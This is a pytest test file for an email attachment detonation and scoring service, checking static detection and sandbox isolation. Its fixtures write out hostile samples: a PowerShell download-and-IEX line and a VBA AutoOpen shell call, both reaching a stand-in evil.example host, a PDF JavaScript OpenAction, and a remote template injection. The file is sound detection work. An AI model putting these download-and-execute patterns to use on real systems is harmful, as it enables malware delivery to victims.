"""Detonation: pure indicators and scoring, target selection, budgets, and the isolated static
worker (detections on crafted files, and proof the isolation holds)."""

from __future__ import annotations

import io
import socket
import struct
import zipfile
from email.message import EmailMessage
from types import SimpleNamespace

import pytest

from app.detonation import budget, sandbox
from app.detonation.targets import normalize_url, select_urls, vt_url_id
from app.indicators import detonation as det
from app.indicators.base import make_indicator
from app.models.schemas import Severity
from app.remediation_d7.service import rule_score_of
from app.scoring.risk_engine import DETONATION_MAX_CONTRIBUTION_POINTS, compute_score

SHA = "ab" * 32


def _r(kind="url", verdict="malicious", provider="urlscan", key="https://evil.example/x", **kw):
    return det.Result(kind=kind, key=key, provider=provider, verdict=verdict, **kw)


# ---- indicators + scoring -----------------------------------------------------------------------


def test_clean_and_unknown_results_add_nothing():
    assert det.findings([_r(verdict="clean"), _r(verdict="unknown"), _r(kind="file", provider="virustotal",
                                                                         verdict="clean", key=SHA)]) == []


def test_each_kind_of_finding():
    ids = {f.id for f in det.findings([
        _r(), _r(key="https://b.example/", verdict="suspicious"),
        _r(kind="file", provider="virustotal", key=SHA, detections=12),
        _r(kind="file", provider="static", key=SHA, behavior=("Macro runs automatically on open",)),
    ])}
    assert ids == det.DETONATION_IDS


def test_suspicious_url_already_malicious_elsewhere_is_not_double_counted():
    out = det.findings([_r(provider="urlscan"), _r(provider="virustotal", verdict="suspicious")])
    assert [f.id for f in out] == [det.URL_MALICIOUS]


def test_detonation_points_are_capped():
    base = [make_indicator(id="X", category="c", title="t", description="d", evidence=[], severity=Severity.LOW, score=10)]
    every = det.findings([
        _r(), _r(key="https://b.example/", verdict="suspicious"),
        _r(kind="file", provider="virustotal", key=SHA), _r(kind="file", provider="static", key=SHA),
    ])
    assert sum(f.score for f in every) > DETONATION_MAX_CONTRIBUTION_POINTS
    assert compute_score(base + every) == 10 + DETONATION_MAX_CONTRIBUTION_POINTS


def test_d7_rules_score_ignores_detonation_and_llm_points():
    case = SimpleNamespace(score=99, llm_intent_risk=4, detonation_points=30)
    assert rule_score_of(case) == 65


def test_evidence_names_the_provider_and_label():
    [f] = det.findings([_r(kind="file", provider="virustotal", key=SHA, detections=7, label="invoice.docm",
                           categories=("trojan.emotet",))])
    assert "invoice.docm — VirusTotal: malicious · 7 engines · trojan.emotet" in f.evidence[0]


# ---- targets ------------------------------------------------------------------------------------


def test_normalize_url_only_http():
    assert normalize_url("HTTPS://Evil.Example/A#frag") == "https://evil.example/A"
    assert normalize_url("javascript:alert(1)") is None
    assert normalize_url("mailto:a@b.c") is None
    assert normalize_url("http://a b.example/") is None


def test_select_urls_skips_own_domain_on_suspicious_but_keeps_shared_hosts():
    hrefs = ["https://news.acme.com/a", "https://bit.ly/x", "https://evil.example/", "https://evil.example/"]
    assert select_urls(hrefs, from_domain="acme.com", verdict="suspicious", limit=5) == [
        "https://bit.ly/x", "https://evil.example"]
    assert select_urls(hrefs, from_domain="acme.com", verdict="malicious", limit=2) == [
        "https://news.acme.com/a", "https://bit.ly/x"]


def test_vt_url_id_is_unpadded_base64url():
    assert vt_url_id("http://a.b/") == "aHR0cDovL2EuYi8"


def test_budget_windows():
    budget.reset()
    assert all(budget.take("virustotal", now=1000.0 + i) for i in range(4))
    assert not budget.take("virustotal", now=1010.0)  # 4/minute
    assert budget.take("virustotal", now=1100.0)  # next minute
    budget.reset()


# ---- static worker: detections ------------------------------------------------------------------


def _ovba_literal(text: bytes) -> bytes:
    """An MS-OVBA CompressedContainer holding `text` as literal tokens only."""
    body = bytearray()
    for i in range(0, len(text), 8):
        body += b"\x00" + text[i:i + 8]
    header = 0x8000 | (0b011 << 12) | (len(body) + 2 - 3)
    return b"\x01" + struct.pack("<H", header) + bytes(body)


def _email(*attachments: tuple[str, bytes]) -> bytes:
    m = EmailMessage()
    m["From"] = "a@evil.example"
    m["To"] = "you@acme.com"
    m["Subject"] = "Invoice"
    m.set_content("See attached.")
    for name, data in attachments:
        m.add_attachment(data, maintype="application", subtype="octet-stream", filename=name)
    return bytes(m)


def _docm(vba_source: bytes) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as z:
        z.writestr("[Content_Types].xml", "<Types/>")
        z.writestr("word/vbaProject.bin", b"\xd0\xcf\x11\xe0junk" + _ovba_literal(vba_source) + b"tail")
    return buf.getvalue()


def _by_name(out):
    return {a["filename"]: a for a in out["attachments"]}


def test_worker_flags_crafted_payloads():
    zip_buf = io.BytesIO()
    with zipfile.ZipFile(zip_buf, "w") as z:
        z.writestr("invoice.js", "var s=new ActiveXObject('WScript.Shell'); var x=new ActiveXObject('MSXML2.XMLHTTP');")
    template = io.BytesIO()
    with zipfile.ZipFile(template, "w") as z:
        z.writestr("[Content_Types].xml", "<Types/>")
        z.writestr("word/_rels/settings.xml.rels",
                   '<Relationship Type="http://schemas.openxmlformats.org/attachedTemplate" '
                   'Target="http://evil.example/t.dotm" TargetMode="External"/>')
    raw = _email(
        ("invoice.docm", _docm(b"Attribute VB_Name = \"M\"\nSub AutoOpen()\nShell \"powershell -enc AAA\"\nEnd Sub\n")),
        ("run.ps1", b"$c=New-Object Net.WebClient; IEX $c.DownloadString('http://evil.example/p.ps1')"),
        ("scan.pdf", b"%PDF-1.4\n1 0 obj<</OpenAction 2 0 R>>\n2 0 obj<</S/JavaScript/JS(app.launchURL('http://evil.example/x'))>>"),
        ("invoice.zip", zip_buf.getvalue()),
        ("remote.docx", template.getvalue()),
        ("notes.txt", b"just text"),
    )
    out = sandbox.analyze_raw_email(raw)
    assert out is not None
    got = _by_name(out)
    assert got["invoice.docm"]["verdict"] == "malicious"
    assert any("automatically" in b for b in got["invoice.docm"]["behaviors"])
    assert got["run.ps1"]["verdict"] == "malicious"
    assert got["run.ps1"]["urls"] == ["http://evil.example/p.ps1"]
    assert got["scan.pdf"]["verdict"] == "malicious"
    assert got["invoice.zip"]["verdict"] == "malicious"
    assert got["invoice.zip"]["urls"] == []  # this member has no link
    assert got["remote.docx"]["verdict"] == "malicious"
    assert got["notes.txt"]["verdict"] == "clean"


def test_links_inside_archive_members_are_extracted():
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as z:
        z.writestr("a.js", "var x=new ActiveXObject('MSXML2.XMLHTTP'); x.open('GET','http://drop.evil.example/p');")
    out = sandbox.analyze_raw_email(_email(("a.zip", buf.getvalue())))
    assert _by_name(out)["a.zip"]["urls"] == ["http://drop.evil.example/p"]


def test_macro_without_auto_exec_is_only_suspicious():
    out = sandbox.analyze_raw_email(_email(("budget.docm", _docm(b"Attribute VB_Name = \"M\"\nSub Total()\nEnd Sub\n"))))
    assert _by_name(out)["budget.docm"]["verdict"] == "suspicious"


def test_obfuscated_pdf_names_are_normalized():
    out = sandbox.analyze_raw_email(_email(("a.pdf", b"%PDF-1.7\n<</#4FpenAction 2 0 R>> <</S/#4Aava#53cript>>")))
    assert _by_name(out)["a.pdf"]["verdict"] == "malicious"


def test_malformed_archive_does_not_crash_the_worker():
    out = sandbox.analyze_raw_email(_email(("broken.zip", b"PK\x03\x04" + b"\x00" * 50)))
    assert _by_name(out)["broken.zip"]["verdict"] == "suspicious"


# ---- static worker: isolation -------------------------------------------------------------------


def test_worker_cannot_reach_the_network():
    srv = socket.socket()
    srv.bind(("127.0.0.1", 0))
    srv.listen()
    try:
        out = sandbox.probe(["--probe-network", "127.0.0.1", str(srv.getsockname()[1])])
    finally:
        srv.close()
    assert out is not None
    probe = out["probe"]
    assert probe["connect"].startswith("blocked")
    assert probe["dns"].startswith("blocked")
    assert probe["raw_socket"].startswith("blocked")
    assert out["isolation"]["network"] == "blocked"


def test_worker_cannot_write_files():
    out = sandbox.probe(["--probe-write"])
    assert out["probe"]["write"].startswith("blocked")


def test_runaway_worker_is_killed():
    assert sandbox.probe(["--probe-cpu"], timeout=3) is None


def test_worker_gets_no_environment(monkeypatch):
    monkeypatch.setenv("SECRET_SHOULD_NOT_LEAK", "x")
    calls = {}
    import subprocess

    real = subprocess.run

    def spy(args, **kw):
        calls["env"] = kw.get("env")
        calls["args"] = args
        return real(args, **kw)

    monkeypatch.setattr(subprocess, "run", spy)
    sandbox.analyze_raw_email(_email(("a.txt", b"x")))
    assert calls["env"] == {}
    assert calls["args"][1:4] == ["-I", "-S", "-B"]
